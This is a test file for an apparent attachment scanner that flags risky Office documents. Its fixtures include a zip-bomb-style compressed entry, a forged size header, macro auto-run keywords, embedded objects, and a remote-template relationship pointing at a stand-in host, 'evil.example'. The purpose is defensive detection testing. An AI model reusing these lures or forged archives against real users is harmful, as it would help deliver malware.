import { describe, expect, it } from 'vitest';
import { strToU8, zipSync } from 'fflate';
import { checkOffice, listZip, readZipEntry } from '../src/checks/office';
import type { AttachmentInput } from '../src/types';
import { ids } from './helpers';

const att = (name: string, bytes: Uint8Array): AttachmentInput => ({ name, size: bytes.length, isInline: false, kind: 'file', bytes });
const BASE = { '[Content_Types].xml': strToU8('<Types/>'), 'word/document.xml': strToU8('<w:document/>') };
const docx = (extra: Record<string, Uint8Array> = {}) => zipSync({ ...BASE, ...extra });
const run = (bytes: Uint8Array, name = 'file.docx') => checkOffice(att(name, bytes));

const OLE_MAGIC = [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1];
const utf16 = (s: string) => Uint8Array.from([...s].flatMap((c) => [c.charCodeAt(0), 0]));
const ole = (...parts: Uint8Array[]) => {
  const pad = new Uint8Array(64);
  return Uint8Array.from([...OLE_MAGIC, ...pad, ...parts.flatMap((p) => [...p, ...pad])]);
};

/** Patch the stated uncompressed size of the only entry in a zip, in both headers. */
function claimSize(zip: Uint8Array, size: number): Uint8Array {
  const out = zip.slice();
  const view = new DataView(out.buffer);
  for (let i = 0; i + 4 <= out.length; i++) {
    const sig = view.getUint32(i, true);
    if (sig === 0x04034b50) view.setUint32(i + 22, size, true);
    if (sig === 0x02014b50) view.setUint32(i + 24, size, true);
  }
  return out;
}

describe('listZip', () => {
  it('lists entries without decompressing them', () => {
    const listed = listZip(docx());
    expect(listed?.entries.map((e) => e.name)).toEqual(['[Content_Types].xml', 'word/document.xml']);
    expect(listed?.encrypted).toBe(false);
  });
  it('returns null for bytes that are not a readable zip', () => {
    expect(listZip(docx().slice(0, 100))).toBeNull();
  });
  it('lists a highly compressed member without expanding it, and refuses to read it', () => {
    const big = zipSync({ 'big.bin': new Uint8Array(11 * 1024 * 1024) });
    expect(big.length).toBeLessThan(100 * 1024);
    expect(listZip(big)?.entries[0].size).toBe(11 * 1024 * 1024);
    expect(readZipEntry(big, 'big.bin')).toBeNull();
  });
  it('rejects a zip whose stated size is impossible for its compressed data', () => {
    const lying = claimSize(zipSync({ 'big.bin': new Uint8Array(1024) }), 0xfffffff0);
    expect(listZip(lying)).toBeNull();
    expect(readZipEntry(lying, 'big.bin')).toBeNull();
  });
  it('reads a small entry', () => {
    expect(readZipEntry(docx(), 'word/document.xml')).toEqual(strToU8('<w:document/>'));
  });
  it('detects encryption from the first header flag', () => {
    const z = docx();
    z[6] |= 1;
    expect(listZip(z)?.encrypted).toBe(true);
  });
});

describe('checkOffice on modern documents', () => {
  it('reports nothing for a plain document', () => {
    expect(run(docx())).toEqual([]);
  });
  it('flags a macro as suspicious', () => {
    const f = run(docx({ 'word/vbaProject.bin': strToU8('Sub Hello()\nEnd Sub') }), 'file.docm');
    expect(f.find((x) => x.id === 'office-macro')?.severity).toBe('suspicious');
    expect(ids(f)).not.toContain('office-macro-autorun');
  });
  it('flags an auto-running macro as high', () => {
    const f = run(docx({ 'word/vbaProject.bin': strToU8('xx document_open yy') }), 'file.docm');
    expect(f.find((x) => x.id === 'office-macro-autorun')?.severity).toBe('high');
    expect(ids(f)).not.toContain('office-macro');
  });
  it('flags a remote template as high', () => {
    const rels = '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>';
    const f = run(docx({ 'word/_rels/settings.xml.rels': strToU8(rels) }));
    expect(f.find((x) => x.id === 'office-external-template')?.severity).toBe('high');
  });
  it('does not flag an ordinary external hyperlink relationship', () => {
    const rels = '<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org" TargetMode="External"/>';
    expect(run(docx({ 'word/_rels/document.xml.rels': strToU8(rels) }))).toEqual([]);
  });
  it('flags an embedded object as suspicious', () => {
    const f = run(docx({ 'word/embeddings/oleObject1.bin': strToU8('x') }));
    expect(f.find((x) => x.id === 'office-ole-object')?.severity).toBe('suspicious');
  });
  it('flags a truncated document as unreadable without throwing', () => {
    const f = run(docx().slice(0, 100));
    expect(f.find((x) => x.id === 'office-unreadable')?.severity).toBe('suspicious');
  });
});

describe('checkOffice on older documents', () => {
  it('reports nothing for a plain one', () => {
    expect(run(ole(utf16('WordDocument')), 'file.doc')).toEqual([]);
  });
  it('flags a password-protected document', () => {
    const f = run(ole(utf16('EncryptedPackage')), 'file.docx');
    expect(f.find((x) => x.id === 'office-encrypted')?.severity).toBe('suspicious');
  });
  it('flags a macro as suspicious', () => {
    const f = run(ole(utf16('_VBA_PROJECT')), 'file.doc');
    expect(f.find((x) => x.id === 'office-macro')?.severity).toBe('suspicious');
  });
  it('flags an auto-running macro as high', () => {
    const f = run(ole(utf16('_VBA_PROJECT'), strToU8('AutoOpen')), 'file.doc');
    expect(f.find((x) => x.id === 'office-macro-autorun')?.severity).toBe('high');
  });
});
